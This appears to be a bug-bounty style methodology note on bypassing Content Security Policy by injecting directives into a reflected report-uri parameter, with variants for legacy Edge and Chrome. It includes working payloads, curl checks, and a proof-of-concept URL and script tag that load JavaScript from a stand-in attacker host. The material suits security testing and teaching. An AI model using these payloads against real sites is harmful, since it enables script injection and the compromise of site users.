# CSP Bypass via Policy Injection and Directive Override

## Overview

User-controlled input reflected into `Content-Security-Policy` header — commonly inside `report-uri`/`report-to` — attacker injects semicolon to append arbitrary CSP directives. Edge drops entire policy on invalid syntax; Chrome honours `script-src-elem` overriding existing `script-src`.

## Indicators of Vulnerability

- CSP header contains URL query param value verbatim
- Reflected value inside `report-uri`/`report-to`
- Canary in param appears inside CSP header
- Semicolons in injected value create parseable directive boundaries

```bash
curl -sI "https://target.example.com/page?param=CANARY" | grep -i content-security-policy
```

## Variant 1: Edge — Drop Entire Policy via Invalid Directive Syntax

**Payload:**
```
token=SOMETOKEN;_
```

`_` = unrecognized directive → Edge treats policy malformed → drops entirely → unrestricted exec.

### Example

```http
GET /page?token=SOMETOKEN;_ HTTP/1.1
Host: target.example.com
```

```
Content-Security-Policy: ... script-src https://*.target.example.com 'unsafe-inline' 'unsafe-eval'; report-uri /api/log/csp?token=SOMETOKEN;_
```

Effect: No effective CSP.

## Variant 2: Chrome — Override `script-src` with `script-src-elem`

**Payload:**
```
token=SOMETOKEN;script-src-elem *
```

`script-src-elem` in Chrome 75+ takes precedence over `script-src` for `<script>` elements. Wildcard `*` permits any HTTP/HTTPS.

```http
GET /page?token=SOMETOKEN;script-src-elem%20* HTTP/1.1
Host: target.example.com
```

```
Content-Security-Policy: ... report-uri /api/log/csp?token=SOMETOKEN;script-src-elem *
```

**PoC URL:**
```
https://target.example.com/page?token=SOMETOKEN;script-src-elem+*&content=<script+src="https://attacker.example.com/xss.js"></script>
```

## Validation

```bash
# CONFIRM
curl -sI "https://target.example.com/page?token=CANARY123" | grep -i content-security-policy

# Edge (Variant 1)
curl -sI "https://target.example.com/page?token=SOMETOKEN;_" | grep -i content-security-policy

# Chrome (Variant 2)
curl -sI "https://target.example.com/page?token=SOMETOKEN;script-src-elem%20*" | grep -i content-security-policy
```

**Combine with XSS:**
```html
<script src="https://attacker.example.com/payload.js"></script>
```

## Key Directives for Injection

| Payload | Browser | Effect |
|---|---|---|
| `;_` | Legacy Edge | Drops entire CSP policy |
| `;script-src-elem *` | Chrome 75+ | Overrides `script-src` for `<script>` elements |
| `;script-src-attr 'unsafe-inline'` | Chrome 75+ | Overrides event handler inline script restrictions |

## Key Takeaways

- User-controlled values in any part of CSP header = policy injection vector; `report-uri`/`report-to` most common.
- CSP directives semicolon-delimited → single `;` = sufficient to append attacker directives.
- Injection alone doesn't exec JS — must combine w/ separate XSS on same page.
- Severity: P3 (reflected XSS enablement) / P2 (stored XSS enablement).
